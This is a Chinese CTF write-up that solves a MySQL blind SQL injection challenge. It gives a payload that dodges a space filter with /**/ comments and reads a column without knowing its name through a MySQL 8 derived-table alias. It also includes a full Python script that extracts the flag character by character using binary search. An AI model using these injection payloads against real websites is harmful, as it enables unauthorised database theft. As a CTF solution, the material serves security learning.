# 丹特丽安の書架_revenge

这题是week1题目的加强版，ban掉了空格以及information\_schema，需要用无列名注入的方法去做

表名可以验证，和上一道题一样是`security`，但是列名是随机化的，用 MySQL 8 派生表位置别名按列序读取

核心payload：

```sql
6'/**/and/**/(
  (select/**/c5/**/from/**/
    (select/**/*/**/from/**/security)/**/as/**/t(c1,c2,c3,c4,c5)
   /**/where/**/c1=6/**/limit/**/1)='SYC{...}'
)#
```

参考exp:

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
利用链：
  1. 单引号闭合 id='$id'，用 # 注释尾部；
  2. 表名 security 已知/可爆破，第 6 行是页面上隐藏的那一册；
  3. 列名被随机化，但 MySQL 8 支持派生表列别名：
         (select * from security) as t(c1,c2,c3,c4,c5)
     于是不用知道真实列名，就能按位置取 c5（flag）；
  4. 用 char_length / ascii(substr()) 二分逐字符读出 flag。
"""

import re
import sys
import time
import urllib.parse
import urllib.request

DEFAULT_BASE = "http://80-a8c13a18-9998-4439-a3d5-b28125951948.challenge.ctfplus.cn"
BASE = (sys.argv[1] if len(sys.argv) > 1 else DEFAULT_BASE).rstrip("/") + "/"

TABLE = "security"
ROW = 6

# 派生表位置列别名：c1..c5 对应真实表的第 1..5 列
# 第 6 行的 c1 = 6，c5 = flag
EXPR = (
    "(select/**/c5/**/from/**/"
    "(select/**/*/**/from/**/%s)/**/as/**/t(c1,c2,c3,c4,c5)"
    "/**/where/**/c1=%d/**/limit/**/1)" % (TABLE, ROW)
)

def oracle(payload, retries=6):
    """发送 id payload，返回 True=HIT / False=MISS。"""
    url = BASE + "?id=" + urllib.parse.quote(payload, safe="")
    last = None
    for _ in range(retries):
        try:
            req = urllib.request.Request(
                url, headers={"User-Agent": "Mozilla/5.0", "Connection": "close"}
            )
            body = urllib.request.urlopen(req, timeout=20).read().decode("utf-8", "replace")
            m = re.search(r'name="x-verdict" content="(HIT|MISS)"', body)
            if m:
                return m.group(1) == "HIT"
            last = "no x-verdict in response"
        except Exception as e:
            last = repr(e)
        time.sleep(0.6)
    raise RuntimeError("oracle failed: %s (%s)" % (payload, last))

def ask(cond):
    """在 id=6 这一行上执行布尔条件。"""
    return oracle("%d'/**/and/**/(%s)#" % (ROW, cond))

def get_length():
    lo, hi = 0, 256
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if ask("char_length(%s)>=%d" % (EXPR, mid)):
            lo = mid
        else:
            hi = mid - 1
    return lo

def get_char(pos):
    lo, hi = 0, 127
    while lo < hi:
        mid = (lo + hi) // 2
        if ask("ascii(substr(%s,%d,1))>%d" % (EXPR, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def main():
    print("[*] target : %s" % BASE)
    print("[*] table  : %s, row %d, column c5" % (TABLE, ROW))

    # 0. oracle 自检
    if not ask("1=1") or ask("1=2"):
        sys.exit("[-] oracle sanity check failed")
    if not ask("%s/**/is/**/not/**/null" % EXPR):
        sys.exit("[-] cannot read %s.%s row %d" % (TABLE, "c5", ROW))
    print("[+] oracle ok, target row is readable")

    # 1. 长度
    n = get_length()
    print("[+] length = %d" % n)

    # 2. 逐字符二分
    out = []
    for pos in range(1, n + 1):
        ch = get_char(pos)
        if ch == "\x00":
            print("[!] got NUL at position %d, stop" % pos)
            break
        out.append(ch)
        print("    %s" % "".join(out), flush=True)

    flag = "".join(out)
    print("\n[+] flag = %s" % flag)

    # 3. 整串复核：真值 HIT，少一位必须 MISS
    exact = ask("%s='%s'" % (EXPR, flag))
    negative = ask("%s='%s'" % (EXPR, flag[:-1])) if flag else True
    print("[+] exact match   : %s" % exact)
    print("[+] negative check: %s" % negative)
    if not exact or negative:
        sys.exit("[-] verification failed")
    print("[+] verified")

if __name__ == "__main__":
    main()

```
